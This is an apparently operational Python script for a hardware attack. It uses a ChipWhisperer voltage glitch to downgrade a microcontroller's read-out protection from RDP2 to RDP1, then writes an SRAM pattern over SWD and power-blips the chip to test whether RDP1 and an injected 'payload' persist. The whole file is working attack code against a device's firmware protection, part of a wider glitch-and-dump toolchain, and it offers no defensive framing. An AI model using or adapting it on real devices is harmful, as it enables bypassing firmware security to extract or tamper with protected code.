#!/usr/bin/env python
"""sram_remanence_test.py - does SRAM *and* RDP1 survive the feed-held blip?
Direct SWD test, no payload/boot/UART dependency.

  downgrade -> RDP1/SWD -> write a known pattern to SRAM -> feed HELD -> detach SWD ->
  hold NRST LOW (so the firmware never runs and can't trample SRAM) -> blip VDD
  (feed holds VCAP) -> reconnect SWD -> read the pattern back.

Outcomes:
  SWD reconnects + pattern intact -> SRAM & RDP1 both survive -> payload WILL persist;
                                     any greet failure is pure boot-mode/re-glitch.
  SWD reconnects + pattern wrong  -> RDP1 held but SRAM didn't survive (feed too weak).
  SWD won't reconnect             -> RDP reverted to RDP2 -> re-glitch is mandatory.

Env: EXT_MIN(132900) EXT_MAX(133600) REPEAT(11) BLIP_MS(1.5) NWORDS(64) HOLD_NRST(1)
Run: /home/tdaly/.cwvenv/bin/python sram_remanence_test.py
"""
import os, time, chipwhisperer as cw
import fpb_jg_dump as J

EXT_MIN=int(os.environ.get('EXT_MIN',132900)); EXT_MAX=int(os.environ.get('EXT_MAX',133600))
REPEAT=int(os.environ.get('REPEAT',11)); BLIP=float(os.environ.get('BLIP_MS',1.5))/1000.0
NWORDS=int(os.environ.get('NWORDS',64)); HOLD_NRST=os.environ.get('HOLD_NRST','1')=='1'
J.EXT_MIN=EXT_MIN; J.EXT_MAX=EXT_MAX; J.REPEAT=REPEAT      # land_rdp1 reads these module globals
NRST=J.NRST; SRAM=J.SRAM

def main():
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try: scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

    # (1) downgrade -> RDP1/SWD (feed CUT for clean POR)
    J.feed(cut=True)
    print(f'[.] downgrade -> RDP1  (ext {EXT_MIN}-{EXT_MAX}, rep {REPEAT}) ...',flush=True)
    J.land_rdp1(scope)
    print(f'[+] RDP1 landed, RDP=0x{J.rdp_of():02x}',flush=True)

    # (2) write a distinct pattern (each word unique so trampling/decay is obvious)
    pat=[(0xDEAD0000 | i) for i in range(NWORDS)]
    for i,w in enumerate(pat): J._dev.set_mem32(SRAM+4*i, w)
    rb=[J._dev.get_mem32(SRAM+4*i) for i in range(NWORDS)]
    if rb!=pat: print('[!] SRAM write verify FAILED pre-blip - abort'); return
    print(f'[+] wrote {NWORDS} words @0x{SRAM:08x}, verify OK ([0]=0x{rb[0]:08x} [63]=0x{rb[-1]:08x})',flush=True)

    # (3) feed HELD, clear DEBUGEN, detach SWD, hold NRST low so nothing runs
    J.feed(cut=False)
    J._dev.set_mem32(0xE000EDFC,0); J._dev.set_mem32(0xE000EDF0,0xA05F0000); time.sleep(0.02)
    J.swd_release()
    if HOLD_NRST: setattr(scope.io,NRST,'gpio_low')

    # (4) the blip
    print(f'[.] BLIP: VDD off {BLIP*1000:.1f}ms (feed holds VCAP), NRST={"LOW" if HOLD_NRST else "released"}',flush=True)
    scope.io.target_pwr=False; time.sleep(BLIP)
    scope.io.target_pwr=True; time.sleep(0.2)

    # (5) reconnect SWD + read back
    dev=None
    for i in range(16):
        if J.swd_try() is not None: dev=J._dev; break
        if i in (5,9): J.usbreset_stlink(); time.sleep(1.0)
        else: time.sleep(0.3)
    if dev is None:
        print('[!!!] SWD did NOT reconnect after blip -> RDP reverted to RDP2 (re-glitch mandatory).',flush=True)
        print('      (if HOLD_NRST=1, re-run HOLD_NRST=0 to rule out connect-under-reset).',flush=True)
        setattr(scope.io,NRST,'high_z'); return
    rdp=J.rdp_of()
    print(f'[+] SWD RECONNECTED, RDP=0x{rdp:02x} ({"RDP1 HELD" if rdp==0xff else "NOT RDP1"})',flush=True)
    rb2=[J._dev.get_mem32(SRAM+4*i) for i in range(NWORDS)]
    good=sum(1 for a,b in zip(pat,rb2) if a==b)
    print(f'[=] SRAM survival: {good}/{NWORDS} words intact',flush=True)
    if good==NWORDS and rdp==0xff:
        print('[+++] SRAM FULLY SURVIVED + RDP1 HELD. Payload WILL persist; a silent greet = boot-mode/re-glitch only.',flush=True)
    elif good==NWORDS:
        print('[+] SRAM survived, but RDP reverted -> need re-glitch on the blip (but SRAM-hold works).',flush=True)
    else:
        print(f'[!] SRAM did NOT fully survive: [0] 0x{pat[0]:08x}->0x{rb2[0]:08x}  [1] 0x{pat[1]:08x}->0x{rb2[1]:08x}',flush=True)
    setattr(scope.io,NRST,'high_z')
    try: scope.dis()
    except Exception: pass

if __name__=='__main__':
    main()
